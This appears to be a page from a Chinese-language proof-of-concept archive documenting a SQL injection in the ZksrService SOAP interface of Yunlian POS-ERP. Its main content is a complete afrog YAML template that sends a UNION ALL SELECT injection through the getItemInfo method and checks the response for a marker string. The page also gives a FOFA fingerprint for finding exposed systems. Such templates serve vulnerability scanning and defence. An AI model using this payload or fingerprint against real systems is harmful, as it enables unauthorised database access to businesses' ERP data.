---
title: 'yunlian-pos-erp-zksrservice-sqli: Yunlian POS-ERP ZksrService SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: Yunlian POS ERP ZksrService
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yunlian-pos-erp-zksrservice-sqli.yaml
biupoc_url: https://poc.biu.life/ti/MBuUOlZvy_be4i3zJD2IxlwyOz5FA1hdkea8lU9nHw4zpdNynKLgCOsAXdz3g7Y8tzx_cfBx-lXh8Zr-M6gk-mpgXvs2cPFREH6wyJyxTGVuvvIqSs7Mkf3i
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%91%E8%BF%9EPOS-ERP%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%BA%91%E8%BF%9EPOS-ERP%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FZksrService%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
---

# yunlian-pos-erp-zksrservice-sqli: Yunlian POS-ERP ZksrService SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MBuUOlZvy_be4i3zJD2IxlwyOz5FA1hdkea8lU9nHw4zpdNynKLgCOsAXdz3g7Y8tzx_cfBx-lXh8Zr-M6gk-mpgXvs2cPFREH6wyJyxTGVuvvIqSs7Mkf3i) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Yunlian POS ERP ZksrService
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Yunlian POS-ERP Management System ZksrService interface has a SQL injection vulnerability.An attacker can execute arbitrary SQL commands through the getItemInfo method.FOFA: title="Powered By chaosZ"

## PoC

```yaml
id: yunlian-pos-erp-zksrservice-sqli
info:
  name: Yunlian POS-ERP ZksrService SQL Injection
  author: ZacharyZcR
  severity: high
  verified: true
  description: |
    Yunlian POS-ERP Management System ZksrService interface has a SQL injection vulnerability.
    An attacker can execute arbitrary SQL commands through the getItemInfo method.
    FOFA: title="Powered By chaosZ"
  reference:
    - https://github.com/wy876/POC/blob/main/%E4%BA%91%E8%BF%9EPOS-ERP%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%BA%91%E8%BF%9EPOS-ERP%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FZksrService%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
  tags: yunlian,erp,sqli
  created: 2024/12/31

rules:
  r0:
    request:
      method: POST
      path: /services/ZksrService
      headers:
        Content-Type: text/xml; charset=UTF-8
        SOAPAction: ""
      body: |
        <soapenv:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soapenv="http://schemas.xmlsoap.org/soap/envelope/" xmlns:web="http://webservice.service.chaosZ.com">
        <soapenv:Header/>
            <soapenv:Body>
                <web:getItemInfo soapenv:encodingStyle="http://schemas.xmlsoap.org/soap/encoding/">
                    <data xsi:type="soapenc:string" xmlns:soapenc="http://schemas.xmlsoap.org/soap/encoding/">{"CargoOwner":"1' UNION ALL SELECT NULL,NULL,NULL,NULL,NULL,NULL,NULL,CHAR(113)+CHAR(112)+CHAR(122)+CHAR(120)+CHAR(113)+CHAR(72)+CHAR(107)+CHAR(78)+CHAR(109)+CHAR(100)+CHAR(82)+CHAR(69)+CHAR(83)+CHAR(118)+CHAR(67)+CHAR(88)+CHAR(109)+CHAR(100)+CHAR(97)+CHAR(105)+CHAR(115)+CHAR(65)+CHAR(107)+CHAR(117)+CHAR(84)+CHAR(74)+CHAR(100)+CHAR(114)+CHAR(116)+CHAR(109)+CHAR(106)+CHAR(119)+CHAR(88)+CHAR(65)+CHAR(108)+CHAR(117)+CHAR(110)+CHAR(109)+CHAR(118)+CHAR(106)+CHAR(65)+CHAR(77)+CHAR(68)+CHAR(112)+CHAR(74)+CHAR(113)+CHAR(112)+CHAR(118)+CHAR(122)+CHAR(113),NULL-- qfYz"}
                    </data>
                </web:getItemInfo>
            </soapenv:Body>
        </soapenv:Envelope>
    expression: response.status == 200 && response.body.bcontains(b'qpzxqHkNmdRESvCXmdaisAkuTJdrtmjwXAlunmvjAMDpJqpvzq')
expression: r0()
```

独立文件：[`pocs/2025/2025_yunlian-pos-erp-zksrservice-sqli-yunlian-pos-erp-zksrservice-sql-injection.yaml`](../../pocs/2025/2025_yunlian-pos-erp-zksrservice-sqli-yunlian-pos-erp-zksrservice-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/yunlian-pos-erp-zksrservice-sqli.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E4%BA%91%E8%BF%9EPOS-ERP%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9F/%E4%BA%91%E8%BF%9EPOS-ERP%E7%AE%A1%E7%90%86%E7%B3%BB%E7%BB%9FZksrService%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.10
